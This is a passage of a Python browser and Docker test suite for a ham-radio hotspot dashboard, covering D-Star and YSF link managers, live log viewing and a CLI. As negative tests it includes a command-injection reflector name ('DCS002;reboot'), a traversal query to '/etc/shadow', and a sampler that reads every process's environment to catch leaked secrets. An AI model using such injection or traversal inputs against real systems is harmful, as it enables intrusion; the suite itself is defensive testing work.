    stand.exec("sh", "-c", 'printf "\\n[D-Star]\\nEnable=1\\n\\n[D-Star Network]\\nEnable=1\\n" >>"$1"', "sh", host_ini)
    stand.exec("sh", "-c", 'rm -f "$2" && touch "$1"', "sh", *markers)

    def calls():
        return [json.loads(line) for line in stand.read(DSTAR_CALLS).decode().splitlines()]

    def rows(selector):
        return v.js("return [...document.querySelectorAll(arguments[0])].map(r => [...r.cells].map(c => "
                    "c.textContent.replace(/\\u00a0/g, ' ').trim()))", selector)

    def reload():
        v.command("/url", {"url": origin + "/manage/#power"})
        v.command("/url", {"url": origin + "/manage/"})

    def choose(name, value):
        v.js("const e=document.querySelector(`#dstarLinkManager [name=\"${arguments[0]}\"]`); e.value=arguments[1];"
             "e.dispatchEvent(new Event('change',{bubbles:true}))", name, value)

    def request(module, ref, letter, action="LINK"):
        wait("D-Star Link Manager form", lambda: v.js("return !!document.querySelector('#dstarLinkManager select[name=Module] option')"))
        choose("Module", module)
        if ref is not None:
            choose("RefName", ref)
        choose("Letter", letter)
        v.js("document.querySelector(`#dstarLinkManager input[name=Link][value=\"${arguments[0]}\"]`).click()", action)
        before = len(calls())
        v.click('#dstarLinkManager input[type=submit]')
        wait("Command Output " + DSTAR_ACCEPTED, lambda: v.js(
            "return [...document.querySelectorAll('td')].some(td => td.textContent.trim() === arguments[0])", DSTAR_ACCEPTED))
        new = calls()[before:]
        equal("one remotecontrold call", len(new), 1)
        call = new[0]
        equal("remotecontrold settings", (call["address"], call["port"], call["password_sha256"], call["home_mode"], call["conf_mode"]),
              ("127.0.0.1", "10022", sha256(DSTAR_PASSWORD.encode()).hexdigest(), "0o700", "0o600"))
        equal("remotecontrold environment", call["env"], ["HOME", "LANG", "PATH"])
        equal("private HOME removed", stand.exists(call["home"]), False)
        wait("form back after 2 s", lambda: v.js("return !!document.querySelector('#dstarLinkManager')"), timeout=8)
        return call["argv"]

    def post(body, csrf=True):
        return v.command('/execute/async', {'script': """const done=arguments[arguments.length-1];
          fetch('/manage/api/links/dstar',{cache:'no-store'}).then(r=>r.json()).then(d=>fetch('/manage/api/links/dstar',
          {method:'POST',headers:{'Content-Type':'application/json','X-GoSpot-CSRF':arguments[1]?d.csrf:''},body:JSON.stringify(arguments[0])}))
          .then(async r=>done([r.status,(await r.text()).trim()]))""", 'args': [body, csrf]})

    def no_password(stage):
        for e in v.events():
            p = e["params"]
            if e["method"] == "Network.requestWillBeSent" and "/api/" in p["request"]["url"]:
                seen.append(p["request"].get("postData", ""))
            if e["method"] == "Network.responseReceived" and "/api/" in p["response"]["url"]:
                try:
                    seen.append(v.cdp("Network.getResponseBody", {"requestId": p["requestId"]})["body"])
                except Exception:  # a body the page dropped carries nothing to leak
                    pass
        texts = {"page": v.js("return document.documentElement.outerHTML"), "network": "\n".join(seen),
                 "logs": stand.read("/tmp/gospot-wizard.log").decode(errors="replace") + stand.read("/tmp/gospot-panel.log").decode(errors="replace")}
        for name, text in texts.items():
            for secret in (DSTAR_PASSWORD, "irc-Secret-3"):
                if secret in text:
                    raise AssertionError(f"{stage}: a gateway password is visible in the {name}")

    links = [["M1ABC  B", "DCS001 C", "Auto", "Never", "Up", "DCS001 C", "DCS", "Outgoing", "06:10:01 Nov 27th"],
             ["M1ABC  B", "", "", "", "Up", "XRF023 A", "DExtra", "Incoming", "06:11:02 Nov 27th"],
             ["M1ABC  B", "", "", "", "Up", "W1CDG", "DPlus", "Incoming", "06:12:03 Nov 27th"],
             ["M1ABC  C", "", "No", "5min", "Down", "None", "--", "----", "----"],
             ["M1ABC  C", "", "", "", "Up", "W1CDG", "DPlus", "Incoming", "06:12:03 Nov 27th"]]
    ccs = [["M1ABC  B", "DL5DI", "CCS", "Incoming", "06:13:04 Nov 27th"]]
    groups = [["STN001 A", "STN001 L", "QA Net", "300", "0"]]
    members = [["06:31:00 Nov 27th", "STN001 A", "2E0ABC"], ["06:33:00 Nov 27th", "STN001 A", "M0XYZ"]]

    def common_panels(stage):
        wait(stage + " reflector links", lambda: rows("#refLinks tr:not(:first-child)") == links, timeout=10)
        equal(stage + " link table title", v.js("return document.querySelector('#refLinks > b')?.textContent"), "D-Star Link Information")
        equal(stage + " CCS rows", rows("#cssConnects table:nth-of-type(1) tr:not(:first-child)"), ccs)
        titles = v.js("return [...document.querySelectorAll('#cssConnects > b')].map(b => b.textContent)")
        equal(stage + " CCS titles", titles, ["Active CCS Connections", "Active Starnet Groups", "Active Starnet Group Members"])
        equal(stage + " StarNet groups", rows("#cssConnects table:nth-of-type(2) tr:not(:first-child)"), groups)
        equal(stage + " StarNet members", rows("#cssConnects table:nth-of-type(3) tr:not(:first-child)"), members)
        wait(stage + " link manager", lambda: v.js("return !!document.querySelector('#dstarLinkManager select[name=Module] option')"))
        equal(stage + " modules", v.js("return [...document.querySelectorAll('#dstarLinkManager select[name=Module] option')].map(o => o.value)"),
              ["M1ABC  B", "M1ABC  C"])
        equal(stage + " reflectors", v.js("return [...document.querySelectorAll('#dstarLinkManager select[name=RefName] option')].map(o => o.textContent)"),
              ["DCS001", "Text Entry", "DCS001", "DCS002", "XLX000", "REF001", "XRF757", "XRF001", "XRF023"])
        equal(stage + " letters", v.js("return [...document.querySelectorAll('#dstarLinkManager select[name=Letter] option')].map(o => o.value).join('')"),
              "C" + "ABCDEFGHIJKLMNOPQRSTUVWXYZ")

    v.events()
    # 1. MMDVMHost with the D-Star network: links, link manager and CCS in the content column
    reload()
    common_panels("MMDVMHost")
    equal("MMDVMHost: no gateway table or D-Star heard lists", v.js("return !!document.querySelector('#lh, #localTx')"), False)
    equal("MMDVMHost: side menu kept", v.js("return !!document.querySelector('.nav')"), True)
    # 2. link, unlink and Text Entry run the fake with exactly the classic arguments
    equal("link", request("M1ABC  C", "XRF023", "A"), ["M1ABC  C", "link", "never", "XRF023 A"])
    equal("unlink", request("M1ABC  B", None, "C", "UNLINK"), ["M1ABC  B", "unlink"])
    wait("form", lambda: v.js("return !!document.querySelector('#dstarLinkManager select[name=RefName]')"))
    choose("RefName", "customOption")
    wait("Text Entry field", lambda: v.js("return !!document.querySelector('#dstarLinkManager input[name=RefName]')"))
    v.type_into('#dstarLinkManager input[name=RefName]', "xlx123")
    equal("Text Entry", request("M1ABC  B", None, "D"), ["M1ABC  B", "link", "never", "XLX123 D"])
    # 3. refused requests run nothing
    before = len(calls())
    for body, csrf, status in (
            ({"action": "LINK", "module": "M1ABC  B", "refName": "DCS002", "letter": "B"}, False, 403),
            ({"action": "LINK", "module": "M1ABC  B", "refName": "DCS002;reboot", "letter": "B", "custom": True}, True, 400),
            ({"action": "UNLINK", "module": "G0XYZ  B"}, True, 422),
            ({"action": "LINK", "module": "M1ABC  B", "refName": "REF999", "letter": "A"}, True, 422)):
        equal(f"refused {body}", post(body, csrf)[0], status)
    equal("self link", post({"action": "LINK", "module": "M1ABC  B", "refName": "M1ABC", "letter": "B", "custom": True}),
          [200, '{"output":"Cannot link to myself - Aborting link request!"}'])
    equal("refused requests ran nothing", len(calls()), before)
    no_password("MMDVMHost")
    # 3b. the classic bare-text message for bad input, shown by the page itself
    choose("RefName", "customOption")
    wait("Text Entry field", lambda: v.js("return !!document.querySelector('#dstarLinkManager input[name=RefName]')"))
    v.type_into('#dstarLinkManager input[name=RefName]', "bad;x")
    v.click('#dstarLinkManager input[type=submit]')
    wait("classic input message", lambda: "Somthing wrong with your input, try again" in v.js("return document.querySelector('.content').innerText"))
    equal("bad input ran nothing", len(calls()), before)
    wait("form back", lambda: v.js("return !!document.querySelector('#dstarLinkManager')"), timeout=8)
    # 4. DStarRepeater controller: D-Star only page, gateway config and Headers.log lists
    stand.exec("sh", "-c", 'rm -f "$1" && touch "$2"', "sh", *markers)
    reload()
    wait("DStarRepeater layout", lambda: v.js("return !!document.querySelector('#lh table') && !document.querySelector('.nav')"), timeout=10)
    equal("gateway software config", rows(".contentwide:not(#sysInfo) > table tr"),
          [["ircDDB Network", "APRS Host", "CCS", "DCS", "DExtra", "DPlus", "D-Rats", "Info", "ircDDB", "Echo", "Log"],
           ["ircv4.openquad.net", "rotate.aprs2.net", "OFF", "ON", "ON", "ON", "OFF", "ON", "ON", "ON", "ON"]])
    common_panels("DStarRepeater")
    heard = [["06:25:00 Nov 27th", "2E0ABC (dPRS)", "CQCQCQ", "M1ABC  B", "M1ABC  G"],
             ["06:23:00 Nov 27th", "PD1RB/IC92 (dPRS)", "CQCQCQ", "PE1RJV B", "REF017 A"],
             ["06:22:00 Nov 27th", "M0XYZ/ID51 (dPRS)", "DCS001CL", "M1ABC  B", "M1ABC  G"],
             ["06:21:00 Nov 27th", "PU2ZHZ/T (dPRS)", "CQCQCQ", "PU2ZHZ B", "DCS007 B"]]
    equal("Gateway Activity", rows("#lh tr:not(:first-child)"), heard)
    equal("Local RF Activity", rows("#localTx tr:not(:first-child)"), [heard[0], heard[2]])
    equal("list titles", v.js("return [document.querySelector('#lh > b').textContent, document.querySelector('#localTx > b').textContent]"),
          ["Gateway Activity", "Local RF Activity"])
    equal("lookup links", v.js("return [...document.querySelectorAll('#lh tr:nth-child(3) a')].map(a => a.href)"),
          ["https://database.radioid.net/database/view?callsign=PD1RB", "https://aprs.fi/#!call=PD1RB*"])
    equal("DStarRepeater unlink", request("M1ABC  C", None, "C", "UNLINK"), ["M1ABC  C", "unlink"])
    no_password("DStarRepeater")
    # 5. YSF Link Manager (ysf_manager.php, #39): FCSHosts.txt repeats FCS00400, as
    # the published host files do; the block must still draw and link it.
    stand.exec("rm", "-f", *markers)
    ysf_ini = conf["CONF_YSFGATEWAY"]
    ysf_before = stand.read(ysf_ini) if stand.exists(ysf_ini) else None
    put(ysf_ini, "[Remote Commands]\nEnable=1\nPort=6073\n\n[Network]\nStartup=FCS00400\n")
    put(f"{hosts}/YSFHosts.txt", "16710;GB SOUTH WEST;South West;192.0.2.71;42000;003;\n")
    put(f"{hosts}/FCSHosts.txt", "FCS00290;Germany 90;FCS002 - Germany 90;;;\nFCS00400;LA ESPANOLA;FCS004 - LA ESPANOLA;;;\n"
                                 "FCS00400;YCS224 SPAIN-LINK;FCS004 - YCS224 SPAIN-LINK;;;\n")
    stand.exec("sh", "-c", 'printf "%s\\n[System Fusion]\\nEnable=1\\n\\n[System Fusion Network]\\nEnable=1\\n" "$2" >"$1"',
               "sh", host_ini, original[0].decode())
    reload()
    ysf_form = ("const b = [...document.querySelectorAll('b')].find(e => e.textContent === 'YSF Link Manager');"
                "const f = b && b.nextElementSibling;")
    wait("YSF Link Manager", lambda: v.js(ysf_form + "return !!(f && f.querySelector('select option'))"), timeout=10)
    equal("YSF reflectors", v.js(ysf_form + "return [...f.querySelectorAll('select option')].map(o => o.value)"),
          ["none", "YSF00001", "YSF00002", "YSF00003", "YSF00004", "YSF16710", "FCS00290", "FCS00400"])
    equal("YSF selected", v.js(ysf_form + "return f.querySelector('select').value"), "FCS00400")
    v.js(ysf_form + "f.querySelector('input[type=radio][value=link]').click(); f.querySelector('input[type=submit]').click()")
    # No YSFGateway listens in the stand: the reply is RemoteCommand's own "Command sent".
    wait("YSF command output", lambda: v.js(
        "return [...document.querySelectorAll('td')].some(td => td.innerText.trim() === arguments[0])",
        'Command sent: "LinkFCS 00400" to port: 6073'), timeout=8)
    if ysf_before is None:
        stand.exec("rm", "-f", ysf_ini)
    else:
        put(ysf_ini, ysf_before.decode())
    stand.exec("rm", "-f", f"{hosts}/YSFHosts.txt", f"{hosts}/FCSHosts.txt")
    # restore the fixture: markers off, original MMDVMHost INI bytes and mode
    stand.exec("rm", "-f", *markers)
    stand.exec("sh", "-c", 'printf "%s" "$2" >"$1" && chown "$3" "$1" && chmod "$4" "$1"', "sh", host_ini, original[0].decode(),
               *RADIO_PERM.split())
    same_pair("D-Star leaves radio files", stand.pair(), original)
    equal("D-Star restarts", stand.restarts(), history)
    print("PASS Chromium D-Star: MMDVMHost with the D-Star network shows D-Star Link Information (module B linked out to DCS001 C, "
          "incoming XRF023 A and dongle W1CDG; module C Down, 5min timer), the D-Star Link Manager and Active CCS Connections with "
          "Starnet groups/members from the classic logs; DStarRepeater adds the gateway software config, Gateway Activity "
          "(newest per station, /TIME dropped) and Local RF Activity without the side menu; link, unlink and Text Entry run the "
          "fake remotecontrold once each with exactly [module, link, never, reflector] / [module, unlink], a private 0700 HOME "
          "with a 0600 .Remote Control (127.0.0.1, remotePort, remotePassword) that is removed afterwards; CSRF 403, bad input "
          "400, unknown module/reflector 422 and self-link run nothing; the gateway passwords never reach the page, network "
          "or logs; the YSF Link Manager draws with FCS00400 repeated in FCSHosts.txt (one option, selected from Startup) and "
          "links it as LinkFCS 00400; radio files and services untouched", flush=True)


LOGS_START = "Starting logging, please wait...\n"
JOURNAL_DIR = "/run/gospot-qa/journal"
JOURNAL_CALLS = "/run/gospot-qa/journalctl-calls"


def exercise_logs(v, stand, origin, folder):
    """Live Logs source selector (LOG-01): fixture logs of MMDVMHost, DMRGateway and
    YSFGateway in GOSPOT_LOG_DIR and one journald unit served by a fake journalctl."""
    from datetime import datetime, timedelta, timezone
    conf = stand_settings(stand)
    logs = conf["GOSPOT_LOG_DIR"]
    now = datetime.now(timezone.utc)
    today, yesterday = now.strftime("%Y-%m-%d"), (now - timedelta(days=1)).strftime("%Y-%m-%d")
    stamp = lambda day, n: f"M: {day} 08:00:{n:02d}.000 "
    files = {
        f"MMDVM-{today}.log": [stamp(today, 1) + "QA-MMDVM-today-1", stamp(today, 2) + "QA-MMDVM-today-2"],
        f"MMDVM-{yesterday}.log": [stamp(yesterday, 1) + "QA-MMDVM-yesterday-1"],
        f"DMRGateway-{today}.log": [stamp(today, 1) + "QA-DMRGW-today-1", stamp(today, 2) + "QA-DMRGW-secret Password=stand-secret-1"],
        f"YSFGateway-{today}.log": [stamp(today, 1) + "QA-YSF-today-1"],
        f"YSFGateway-{yesterday}.log": [stamp(yesterday, 1) + "QA-YSF-yesterday-1"],
    }
    markers = {"mmdvmhost": "QA-MMDVM-", "dmrgateway": "QA-DMRGW-", "ysfgateway": "QA-YSF-", "gospot-panel": "QA-PANEL-"}
    secrets = ("stand-secret-1", "stand-token-2", "stand-secret-3")
    stand.exec("sh", "-c", 'rm -rf "$1" && mkdir -p "$1" && chown mmdvm:mmdvm "$1" && chmod 755 "$1"', "sh", logs)
    for name, lines in files.items():
        stand.exec("sh", "-c", 'printf "%s" "$2" >"$1" && chown mmdvm:mmdvm "$1" && chmod 644 "$1"', "sh",
                   f"{logs}/{name}", "".join(line + "\n" for line in lines))
    install_fake(stand, FAKES / "fake-journalctl", "/usr/bin/journalctl")
    stand.exec("sh", "-c", 'mkdir -p "$1" && chmod 755 "$1" && rm -f "$2" && touch "$2" && chown gospot-wizard "$2"',
               "sh", JOURNAL_DIR, JOURNAL_CALLS)
    # DMRGateway logs into GOSPOT_LOG_DIR, as on a board after the log-levels
    # migration: the fixture's [Log] has no FileLevel (the upstream layout), and
    # the panel, which reads it through RADIO_CONFIG_GROUP (SEC-01), would name it.
    gw_conf = conf["CONF_DMRGATEWAY"]
    gw_before = stand.read(gw_conf)
    edit_ini(stand, gw_conf, f"/^\\[Log\\]$/a FileLevel=1\\nFilePath={logs}")
    base_us = int(now.replace(hour=8, minute=30, second=0, microsecond=0).timestamp() * 1e6)
    journal = []

    def journal_line(n, message):
        us = base_us + n * 1000
        record = {"__CURSOR": f"s=qa;i={n}", "__REALTIME_TIMESTAMP": str(us), "SYSLOG_IDENTIFIER": "gospot-panel",
                  "_PID": "100", "MESSAGE": message}
        journal.append(json.dumps(record))
        stand.exec("sh", "-c", 'printf "%s" "$2" >"$1" && chmod 644 "$1"', "sh",
                   f"{JOURNAL_DIR}/gospot-panel.service.jsonl", "".join(r + "\n" for r in journal))
        at = datetime.fromtimestamp(us / 1e6, timezone.utc)
        return at.strftime("%Y-%m-%d %H:%M:%S.") + f"{at.microsecond // 1000:03d} gospot-panel[100]: " + message

    panel = [journal_line(1, "QA-PANEL-1 started"), journal_line(2, "QA-PANEL-2 token=stand-token-2")]
    host = stand.read("/etc/hostname").decode().strip()
    prefix = "GoSpot_" + ("" if host in ("", "gospot") else host + "_")

    def append(name, line):
        stand.exec("sh", "-c", 'printf "%s\\n" "$2" >>"$1"', "sh", f"{logs}/{name}", line)

    def tail():
        return v.js("return document.querySelector('#tail')?.textContent ?? null")

    def select_value(testid):
        return v.js("return test(arguments[0])?.value ?? null", testid)

    def choose(testid, value):
        v.js("const e=test(arguments[0]); e.value=arguments[1]; e.dispatchEvent(new Event('change',{bubbles:true}))", testid, value)

    def fetch(url):
        return v.command('/execute/async', {'script': """const done=arguments[arguments.length-1];
          fetch(arguments[0],{cache:'no-store'}).then(async r=>done([r.status,r.headers.get('content-disposition'),await r.text()]))""",
                                            'args': [url]})

    def shown_within(line, seconds=2.0):
        start = time.monotonic()
        wait(f"{line!r} not shown within {seconds} s", lambda: line in (tail() or ""), timeout=seconds)
        return time.monotonic() - start

    def livelog_requests():
        urls = [e["params"]["request"]["url"] for e in v.events() if e["method"] == "Network.requestWillBeSent"]
        return [u for u in urls if "/manage/api/livelog" in u]

    def only_ids(urls):
        for u in urls:
            query = dict(p.split("=", 1) for p in urlsplit(u).query.split("&") if p)
            assert set(query) <= {"source", "day", "offset", "cursor"}, u
            assert all("/" not in val and "%2F" not in val.upper() for val in query.values()), u

    def no_secret(stage, text):
        for secret in secrets:
            if secret in text:
                raise AssertionError(f"{stage}: {secret} is visible")

    def open_logs(fragment):
        v.command("/url", {"url": origin + "/manage/#power"})
        wait("power page did not load", lambda: v.js("return document.title.endsWith('Power')"))
        v.command("/url", {"url": origin + "/manage/#" + fragment})
        wait("Live Logs did not load", lambda: (tail() or "").startswith(LOGS_START) and
             v.js("return !test('log-select')?.disabled"))

    # 1. #logs without a source is the classic page: only new lines of today's MMDVMHost log.
    v.events()
    open_logs("logs")
    equal("classic default source", select_value("log-select"), "mmdvmhost")
    v.layout()
    time.sleep(1.5)
    equal("classic page shows no history", tail(), LOGS_START)
    line = stamp(today, 10) + "QA-MMDVM-today-appended"
    append(f"MMDVM-{today}.log", line)
    late = shown_within(line)
    equal("classic page after an append", tail(), LOGS_START + line + "\n")
    equal("classic download link", v.js("return test('log-download').getAttribute('href')"), "/manage/api/livelog/download")
    classic = livelog_requests()
    assert classic and all("source=" not in u for u in classic if "/sources" not in u), classic
    equal("options", v.js("return [...test('log-select').options].filter(o => ['mmdvmhost','dmrgateway','ysfgateway',"
                          "'p25gateway','gospot-panel'].includes(o.value)).map(o => [o.value, o.text, o.disabled])"),
          [["mmdvmhost", "MMDVMHost", False], ["dmrgateway", "DMRGateway", False], ["ysfgateway", "YSFGateway (stopped)", False],
           ["p25gateway", "P25Gateway (no log files, stopped)", True], ["gospot-panel", "gospot-panel (stopped)", False]])

    # 2. Each source shows only its own lines, and an appended line within two seconds.
    expected = {
        "mmdvmhost": [*files[f"MMDVM-{today}.log"], line],
        "dmrgateway": [files[f"DMRGateway-{today}.log"][0], stamp(today, 2) + "QA-DMRGW-secret Password=<hidden>"],
        "ysfgateway": files[f"YSFGateway-{today}.log"],
        "gospot-panel": [panel[0], panel[1].replace("stand-token-2", "<hidden>")],
    }
    appended = {}
    for source, lines in expected.items():
        choose("log-select", source)
        wait(f"{source}: address", lambda: v.js("return location.hash") == "#logs-" + source)
        wait(f"{source}: its log", lambda: tail() == LOGS_START + "".join(f"{x}\n" for x in lines), timeout=10)
        for other, marker in markers.items():
            if other != source:
                assert marker not in tail(), f"{source} shows {other} lines"
        if source == "gospot-panel":
            new = journal_line(3, "QA-PANEL-3 live")
        else:
            name = {"mmdvmhost": "MMDVM", "dmrgateway": "DMRGateway", "ysfgateway": "YSFGateway"}[source] + f"-{today}.log"
            new = stamp(today, 20) + f"{markers[source]}appended Password=stand-secret-3"
            append(name, new)
        late = max(late, shown_within(new.replace("stand-secret-3", "<hidden>")))
        no_secret(source + " window", tail())
        status, disposition, body = fetch(v.js("return test('log-download').getAttribute('href')"))
        equal(source + " download status", status, 200)
        if source == "gospot-panel":
            equal(source + " download name", disposition, f'attachment; filename="{prefix}gospot-panel-{today}.log"')
            equal(source + " download", body, "".join(f"{x}\n" for x in [*lines, new]))
        else:
            equal(source + " download name", disposition, f'attachment; filename="{prefix}{name}"')
            on_disk = stand.read(f"{logs}/{name}").decode()
            equal(source + " download", body, on_disk.replace("stand-secret-1", "<hidden>").replace("stand-secret-3", "<hidden>"))
        no_secret(source + " download", body)
        appended[source] = new
    calls = [json.loads(c) for c in stand.read(JOURNAL_CALLS).decode().splitlines()]
    assert any("-n" in c and "200" in c for c in calls) and any(a.startswith("--after-cursor=s=qa;i=") for c in calls for a in c), calls

    # 3. Another day, its download, and a real browser download of the chosen file.
    choose("log-select", "mmdvmhost")
    wait("mmdvmhost again", lambda: "QA-MMDVM-today-1" in (tail() or ""), timeout=10)
    equal("days", v.js("return [...test('log-day').options].map(o => o.value)"), ["", yesterday])
    choose("log-day", yesterday)
    wait("yesterday's log", lambda: tail() == LOGS_START + files[f"MMDVM-{yesterday}.log"][0] + "\n", timeout=10)
    href = v.js("return test('log-download').getAttribute('href')")
    equal("day download link", href, f"/manage/api/livelog/download?source=mmdvmhost&day={yesterday}")
    status, disposition, body = fetch(href)
    equal("day download", (status, disposition, body),
          (200, f'attachment; filename="{prefix}MMDVM-{yesterday}.log"', stand.read(f"{logs}/MMDVM-{yesterday}.log").decode()))
    choose("log-select", "dmrgateway")
    wait("dmrgateway again", lambda: "QA-DMRGW-today-1" in (tail() or ""), timeout=10)
    saved = folder / f"{prefix}DMRGateway-{today}.log"
    saved.unlink(missing_ok=True)
    v.click(tid("log-download"))
    wait("browser download of the DMRGateway log", lambda: saved.exists() and saved.stat().st_size > 0, timeout=15)
    downloaded = saved.read_text()
    assert "QA-DMRGW-secret Password=<hidden>" in downloaded and "QA-DMRGW-today-1" in downloaded, downloaded
    no_secret("browser download", downloaded)

    # 4. Filter and pause.
    v.type_into(tid("log-filter"), "secret")
    wait("filter", lambda: tail() == stamp(today, 2) + "QA-DMRGW-secret Password=<hidden>")
    v.type_into(tid("log-filter"), "")
    wait("filter cleared", lambda: "QA-DMRGW-today-1" in tail())
    v.click(tid("log-pause"))
    held = stamp(today, 30) + "QA-DMRGW-while-paused"
    append(f"DMRGateway-{today}.log", held)
    time.sleep(2.5)
    assert held not in tail(), "a paused window kept reading"
    v.click(tid("log-pause"))
    late = max(late, shown_within(held))

    # 5. The page sent only ids, days and positions; requests it must refuse: 400, and nothing read for them.
    only_ids(livelog_requests())
    calls_before = stand.read(JOURNAL_CALLS)
    for bad in ("source=../../etc/shadow", "source=nosuch", "source=mmdvmhost&day=2099-01-01", "source=mmdvmhost&day=2026-02-30",
                f"source=mmdvmhost&day=../{today}", f"source=gospot-panel&day={today}", "source=gospot-panel&cursor=bad%20cursor"):
        for path in ("/manage/api/livelog?", "/manage/api/livelog/download?"):
            status = fetch(path + bad)[0]
            equal(path + bad, status, 400)
    equal("refused requests ran no journalctl", stand.read(JOURNAL_CALLS), calls_before)

    # 6. Issue #26: a program whose configuration turns file logging off is named under the selector.
    ysf_conf = conf["CONF_YSFGATEWAY"]
    had = stand.exists(ysf_conf)
    before = stand.read(ysf_conf) if had else None
    stand.exec("sh", "-c", 'printf "%s" "$2" >"$1" && chmod 644 "$1"', "sh", ysf_conf,
               f"[Log]\nDisplayLevel=0\nFileLevel=0\nFilePath={logs}\nFileRoot=YSFGateway\n")
    open_logs("logs-ysfgateway")
    note = "YSFGateway: file logging is off ([Log] FileLevel=0), so it writes no log here."
    wait("logging note", lambda: (v.js("return test('log-logging')?.textContent ?? ''") or "").startswith(note), timeout=10)
    assert ysf_conf not in v.js("return document.body.innerText"), "a configuration path is shown"
    choose("log-select", "dmrgateway")
    wait("no note for DMRGateway", lambda: v.js("return location.hash === '#logs-dmrgateway' && !test('log-logging')"), timeout=10)
    stand.exec("sh", "-c", 'sed -i "s/^FileLevel=0$/FileLevel=1/" "$1"', "sh", ysf_conf)
    open_logs("logs-ysfgateway")
    wait("note gone at FileLevel=1", lambda: "QA-YSF-today-1" in (tail() or "") and v.js("return !test('log-logging')"), timeout=10)
    if had:
        stand.exec("sh", "-c", 'printf "%s" "$2" >"$1"', "sh", ysf_conf, before.decode())
    else:
        stand.exec("rm", "-f", ysf_conf)
    stand.exec("sh", "-c", 'printf "%s" "$2" >"$1"', "sh", gw_conf, gw_before.decode())
    stand.check_private("Live Logs leaves DMRGateway", gw_conf)

    # 7. Mobile: a deep link opens its source; an unknown one falls back to the classic page.
    m = Admin(v.command, origin + "/manage/#power", 390, 844, True)
    wait("power page on mobile", lambda: m.js("return document.title.endsWith('Power')"))
    for source in ("ysfgateway", "gospot-panel"):
        m.command("/url", {"url": origin + "/manage/#logs-" + source})
        wait(f"mobile {source}", lambda: markers[source] + ("today-1" if source == "ysfgateway" else "1") in (tail() or ""), timeout=10)
        equal(f"mobile {source} selected", select_value("log-select"), source)
        for other, marker in markers.items():
            if other != source:
                assert marker not in tail(), f"mobile {source} shows {other} lines"
        m.layout()
        m.command("/url", {"url": origin + "/manage/#power"})
    m.command("/url", {"url": origin + "/manage/#logs-nosuch"})
    wait("unknown deep link", lambda: m.js("return location.hash === '#logs' && test('log-select')?.value === 'mmdvmhost' && "
                                           "(test('log-notice')?.textContent ?? '').startsWith('Unknown log')"), timeout=10)
    print(f"PASS Chromium Live Logs (LOG-01): #logs without a source shows only new MMDVMHost lines with the classic download; "
          f"MMDVMHost, DMRGateway, YSFGateway and the gospot-panel journal each show only their own lines, an appended "
          f"line in at most {late:.1f} s, and download their own file (named by host and day); the day selector shows and "
          f"downloads yesterday's file; Password/token values masked in the window, the API download and a real browser "
          f"download; filter and pause work; traversal, unknown id, bad or foreign day and bad cursor 400 with no journal "
          f"read; requests carry only id/day/offset/cursor; YSFGateway with [Log] FileLevel=0 is named under the selector "
          f"(no path shown; none for DMRGateway, gone at FileLevel=1); mobile deep links #logs-<id> open their source without "
          f"horizontal overflow; an unknown id falls back to the classic page", flush=True)


def exercise_cli(v, stand, origin, original):
    """CLI-01: the gospot command line inside the stand changes the same parameters as the
    page through the same management API; the INI results must be byte-identical. Secrets
    (the admin password, an API key read from stdin) must never reach process arguments,
    environments, output or logs."""
    host, gw = original
    jwt = "eyJhbGciOiJSUzUxMiJ9." + "C" * 640 + "." + "l" * 300
    password = stand.read("/run/credentials/admin-password").decode().strip()
    assert password
    # What the package installs: the wrapper (scripts/build-deb writes the same line with
    # DASHBOARD_LIB_DIR), the management password and certificate in WIZARD_CONFIG_DIR.
    # run.sh --cli points MANAGEMENT_PORT at the stand's HTTPS listener.
    stand.exec("sh", "-euc", """
      dir=$(sed -n 's/^WIZARD_CONFIG_DIR=//p' /etc/gospot/gospot.conf)
      install -d -m 755 "$dir"
      install -m 600 /run/credentials/admin-password "$dir/admin-password"
      install -m 644 /run/credentials/cert.pem "$dir/tls-cert.pem"
      printf '#!/bin/sh\\nexec /usr/local/bin/gospot-wizard cli "$@"\\n' > /usr/local/bin/gospot
      chmod 755 /usr/local/bin/gospot
      rm -f /etc/bmapi.key /run/gospot-qa/stop-sampler /run/gospot-qa/cmdlines
      # The MMDVMHost controller, so the Configuration page shows its DMR section (as --configure).
      printf '[Modem]\\nHardware=zumspotgpio\\n' > /etc/dstar-radio.mmdvmhost""")
    sampler = """import os, time
out = open('/run/gospot-qa/cmdlines', 'ab')
while not os.path.exists('/run/gospot-qa/stop-sampler'):
    for p in os.listdir('/proc'):
        if p.isdigit():
            for name in ('cmdline', 'environ'):
                try:
                    out.write(open('/proc/%s/%s' % (p, name), 'rb').read().replace(b'\\0', b' ') + b'\\n')
                except OSError:
                    pass
    time.sleep(0.005)
"""
    subprocess.run(["docker", "exec", "-d", "--user", "0", stand.name, "python3", "-c", sampler], check=True, timeout=15)
    ran = []

    def gospot(*args, stdin=b"", user="0", code=0):
        r = subprocess.run(["docker", "exec", "-i", "--user", user, stand.name, "gospot", *args], input=stdin,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=120)
        ran.append(" ".join(args))
        if r.returncode != code:
            raise AssertionError(f"gospot {' '.join(args)}: exit {r.returncode}, want {code}: "
                                 f"{r.stdout.decode()[-400:]} {r.stderr.decode()[-400:]}")
        for secret in (jwt, password):
            if secret.encode() in r.stdout or secret.encode() in r.stderr:
                raise AssertionError(f"gospot {' '.join(args)} printed a secret")
        return r.stdout.decode(), r.stderr.decode()

    def put(path, data):
        # Back to the fixture bytes; cat > keeps the file's owner and mode.
        subprocess.run(["docker", "exec", "-i", "--user", "0", stand.name, "sh", "-c", 'cat > "$1"', "sh", path],
                       input=data, check=True, timeout=15)

    def restore():
        put("/etc/MMDVM-Host.ini", host)
        put("/etc/DMRGateway.ini", gw)
        same_pair("fixture restored", stand.pair(), original)

    def configuration():
        v.command("/url", {"url": origin + "/manage/#expert"})
        v.command("/url", {"url": origin + "/manage/#configuration"})
        wait("configuration did not load", lambda: v.js("return document.querySelectorAll('.section h2').length > 3"))

    def config_apply():
        click_apply(v)
        wait_applied(v, timeout=20)

    def expert(fragment, ready):
        v.command("/url", {"url": origin + "/manage/#expert"})
        v.command("/url", {"url": origin + "/manage/#" + fragment})
        wait(fragment + " did not load", lambda: v.js(ready), timeout=20)

    # 0. Reads: no secret needed for the status panel; the management API needs root.
    out, _ = gospot("--json", "version")
    assert json.loads(out)["cli"], out
    out, _ = gospot("--json", "status")
    assert "dashboard" in json.loads(out), out
    _, err = gospot("config", "show", user="mmdvm", code=1)
    assert "sudo" in err, err
    # The CLI's own message reaches the operator whole (the secret masker once
    # printed "needs the admin password: <hidden> it with sudo").
    _, err = gospot("config", "set", "dmrColorCode=1", user="mmdvm", code=1)
    equal("CLI message without sudo", err,
